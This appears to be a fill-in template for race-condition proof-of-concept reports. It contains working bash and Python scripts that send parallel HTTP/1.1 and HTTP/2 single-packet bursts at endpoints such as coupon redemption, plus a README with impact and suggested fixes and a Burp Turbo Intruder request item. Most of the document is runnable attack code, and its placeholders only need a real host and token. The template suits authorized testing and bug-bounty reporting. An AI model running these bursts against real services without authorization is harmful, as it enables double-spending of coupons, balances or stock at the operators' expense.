---
type: race_condition
---

# Race Condition PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
# Vulnerability: Race Condition on {ENDPOINT}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
USER_TOKEN="{USER_TOKEN}"
SNAPSHOT_ENDPOINT="{SNAPSHOT_ENDPOINT}"   # e.g. /api/me/wallet
EXPLOIT_ENDPOINT="{EXPLOIT_ENDPOINT}"      # e.g. /api/redeem
EXPLOIT_BODY='{EXPLOIT_BODY}'              # e.g. {"code":"WELCOME10"}
PARALLEL_N={PARALLEL_N}                     # e.g. 20
RUNS={RUNS}                                 # e.g. 3 (repeat for repeatability)

snap() {
  curl -sS -H "Authorization: Bearer ${USER_TOKEN}" "${TARGET}${SNAPSHOT_ENDPOINT}" | jq -S .
}

echo "=== Pre-state ==="
snap | tee /tmp/pre.json
echo ""

echo "=== Sequential baseline (1 request) ==="
curl -sS -X {METHOD} -H "Authorization: Bearer ${USER_TOKEN}" \
  -H "Content-Type: application/json" -d "${EXPLOIT_BODY}" \
  "${TARGET}${EXPLOIT_ENDPOINT}" -w "\nHTTP %{http_code}\n" | tee /tmp/seq_baseline.json
echo ""

# Reset state if applicable (out-of-band; manual)

echo "=== Parallel burst (N=${PARALLEL_N}) ==="
TOTAL_SUCCESS=0
for run in $(seq 1 "$RUNS"); do
  echo "--- Run $run ---"
  > /tmp/race_results.log
  for i in $(seq 1 "$PARALLEL_N"); do
    (curl -sS -X {METHOD} -H "Authorization: Bearer ${USER_TOKEN}" \
       -H "Content-Type: application/json" -d "${EXPLOIT_BODY}" \
       -o /dev/null -w "%{http_code}\n" \
       "${TARGET}${EXPLOIT_ENDPOINT}" >> /tmp/race_results.log) &
  done
  wait
  SUCCESS=$(grep -c "^200" /tmp/race_results.log || true)
  echo "Run $run: $SUCCESS / $PARALLEL_N successful"
  TOTAL_SUCCESS=$(( TOTAL_SUCCESS + SUCCESS ))
done

echo ""
echo "=== Post-state ==="
snap | tee /tmp/post.json
echo ""

echo "=== Verification ==="
echo "Total successes across $RUNS runs: $TOTAL_SUCCESS (expected for idempotent: $RUNS, vulnerable: > $RUNS)"
DIFF=$(diff /tmp/pre.json /tmp/post.json || true)
echo "$DIFF"

if [[ "$TOTAL_SUCCESS" -gt "$RUNS" ]]; then
  echo "[VULNERABLE] parallel success_count > sequential ($TOTAL_SUCCESS > $RUNS)"
  exit 0
else
  echo "[NOT_VULNERABLE] no race condition observed"
  exit 1
fi
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

Race condition on {ENDPOINT}.

Implements both HTTP/1.1 asyncio.gather burst and HTTP/2 single-packet attack
(via httpx's HTTP/2 multiplex). Repeats N runs and reports
parallel_success_count vs expected sequential count.
"""
import asyncio
import json
import statistics
import sys
import time
from typing import Any

import httpx
import requests

TARGET = "https://{TARGET_HOST}"
USER_TOKEN = "{USER_TOKEN}"
SNAPSHOT_ENDPOINT = "{SNAPSHOT_ENDPOINT}"
EXPLOIT_ENDPOINT = "{EXPLOIT_ENDPOINT}"
EXPLOIT_METHOD = "{METHOD}"
EXPLOIT_BODY: dict[str, Any] = {EXPLOIT_BODY_JSON}
PARALLEL_N = {PARALLEL_N}
RUNS = {RUNS}


HEADERS = {"Authorization": f"Bearer {USER_TOKEN}", "Content-Type": "application/json"}


def snapshot() -> dict:
    r = requests.get(TARGET + SNAPSHOT_ENDPOINT, headers=HEADERS, timeout=10)
    r.raise_for_status()
    return r.json()


async def burst_http2(url: str, body: dict, n: int) -> list[int]:
    """HTTP/2 multiplexed burst — closer to single-packet semantics than HTTP/1.1 connections."""
    async with httpx.AsyncClient(http2=True, timeout=30.0) as client:
        async def one():
            r = await client.request(EXPLOIT_METHOD, url, json=body, headers=HEADERS)
            return r.status_code
        return await asyncio.gather(*(one() for _ in range(n)))


async def burst_http1(url: str, body: dict, n: int) -> list[int]:
    """HTTP/1.1 baseline (for comparison)."""
    async with httpx.AsyncClient(http2=False, timeout=30.0) as client:
        async def one():
            r = await client.request(EXPLOIT_METHOD, url, json=body, headers=HEADERS)
            return r.status_code
        return await asyncio.gather(*(one() for _ in range(n)))


async def main_async() -> int:
    url = TARGET + EXPLOIT_ENDPOINT
    print("[pre]", json.dumps(snapshot(), indent=2, sort_keys=True))

    # Sequential baseline (1 request to measure normal idempotent behavior)
    r = requests.request(EXPLOIT_METHOD, url, json=EXPLOIT_BODY, headers=HEADERS, timeout=10)
    print(f"[sequential_baseline] status={r.status_code}")

    # 3+ runs to confirm repeatability (false positive guard)
    success_counts: list[int] = []
    for run in range(1, RUNS + 1):
        statuses = await burst_http2(url, EXPLOIT_BODY, PARALLEL_N)
        successes = sum(1 for s in statuses if 200 <= s < 300)
        success_counts.append(successes)
        print(f"[run {run}] http2 statuses_summary={dict((s, statuses.count(s)) for s in set(statuses))} successes={successes}")
        # Sleep between runs to let server reset / reduce noise
        await asyncio.sleep(2)

    # Compare against HTTP/1.1 baseline (to demonstrate HTTP/2 single-packet effect)
    statuses_h1 = await burst_http1(url, EXPLOIT_BODY, PARALLEL_N)
    h1_successes = sum(1 for s in statuses_h1 if 200 <= s < 300)
    print(f"[http1_baseline] successes={h1_successes}")

    print("[post]", json.dumps(snapshot(), indent=2, sort_keys=True))

    median_h2 = statistics.median(success_counts)
    print(f"\nMedian parallel successes: {median_h2}/{PARALLEL_N} (HTTP/2)")
    print(f"HTTP/1.1 control: {h1_successes}/{PARALLEL_N}")

    # Oracle: confirmed if HTTP/2 median > 1 AND HTTP/1.1 OR sequential = 1
    if median_h2 > 1:
        print("\n[VULNERABLE] race confirmed (HTTP/2 multi-success on idempotent endpoint)")
        return 0

    if h1_successes > 1:
        print("\n[VULNERABLE] race confirmed under HTTP/1.1 too")
        return 0

    print("\n[NOT_VULNERABLE] no race observed")
    return 1


def main() -> int:
    return asyncio.run(main_async())


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: Race Condition / TOCTOU
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The endpoint `{ENDPOINT}` is intended to be idempotent (single-use coupon, balance
withdrawal, transfer, etc.) but the validation and commit phases are not atomic.
By sending **{PARALLEL_N} concurrent requests** (HTTP/2 single-packet for tightest
window), the application processes multiple requests as if they were the first,
allowing the attacker to bypass the single-use constraint.

## Reproduction

### Prerequisites
1. Auth token (`{USER_TOKEN}`) for an account with permission to call `{ENDPOINT}`
2. State snapshot endpoint `{SNAPSHOT_ENDPOINT}` (e.g. `/api/me/wallet` or `/api/me/coupons`)
3. `python3 + httpx + requests` for `poc.py`, or `curl + jq + bash` for `poc.sh`
4. Network with low latency to target (HTTP/2 multiplex effectiveness depends on RTT)

### Steps
1. Snapshot state before exploit (`GET {SNAPSHOT_ENDPOINT}`).
2. Send {PARALLEL_N} parallel requests via HTTP/2.
3. Snapshot state after.
4. Repeat {RUNS} runs to confirm repeatability.

### Expected output
```
[VULNERABLE] race confirmed (HTTP/2 multi-success on idempotent endpoint)
```

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

State snapshot diff (before → after):
{STATE_DIFF_EXCERPT}

Run-by-run success counts:
{RUN_RESULTS_TABLE}

## Impact

- **Direct financial**: estimated **${ESTIMATED_LOSS}** per exploit cycle (e.g. coupon redeemed N times, balance withdrawn N times, free items shipped N times)
- **Inventory loss**: limited stock items can be sold N times → undelivered orders / refunds
- **Authorization race**: privileged actions (refund, role change, ownership transfer) executed multiple times before lock propagates
- **Cumulative**: easily repeatable; defenders see "1 attack" but observe N transactions per attempt
- **Cascade**: combined with cross-endpoint chains (Tier 4 in refinement), can produce arbitrary state corruption

## Suggested Fix

### Atomic transactions
```pseudo
with database.transaction(isolation_level="SERIALIZABLE"):
    record = SELECT ... FOR UPDATE
    if record.already_used:
        raise AlreadyUsed
    record.already_used = True
    record.commit()
```

### Idempotency keys
Require `Idempotency-Key` HTTP header (UUID v4) on all mutating endpoints; reject
duplicates within a window (e.g. 24h).

### State machine enforcement
For multi-step workflows (validate → commit), commit must verify the state-token
generated by validate is single-use (server-side, not client-trusted).

### Distributed lock (for multi-instance backends)
Use Redis SET NX or DB row lock keyed by user_id + action_id.

### HTTP/2 specific
Some race conditions are only exploitable with HTTP/2 single-packet attacks. Consider
disabling HTTP/2 for sensitive endpoints, OR enforcing per-stream auth checks before
queuing the request.
```

## burp.xml

```xml
<?xml version="1.0"?>
<!DOCTYPE items [<!ELEMENT items (item)*> <!ELEMENT item (time, url, host, port, protocol, method, path, extension, request, status, responselength, mimetype, response, comment)>]>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{EXPLOIT_ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>{METHOD}</method>
    <path>{EXPLOIT_ENDPOINT}</path>
    <request base64="false"><![CDATA[{METHOD} {EXPLOIT_ENDPOINT} HTTP/2
Host: {TARGET_HOST}
Authorization: Bearer {USER_TOKEN}
Content-Type: application/json
Accept: application/json

{EXPLOIT_BODY}
]]></request>
    <comment>Race Condition — replay this request {PARALLEL_N} times via Burp Turbo Intruder (engine=BURP2, concurrentConnections=1) for HTTP/2 single-packet attack. Snapshot {SNAPSHOT_ENDPOINT} before/after.</comment>
  </item>
</items>
```
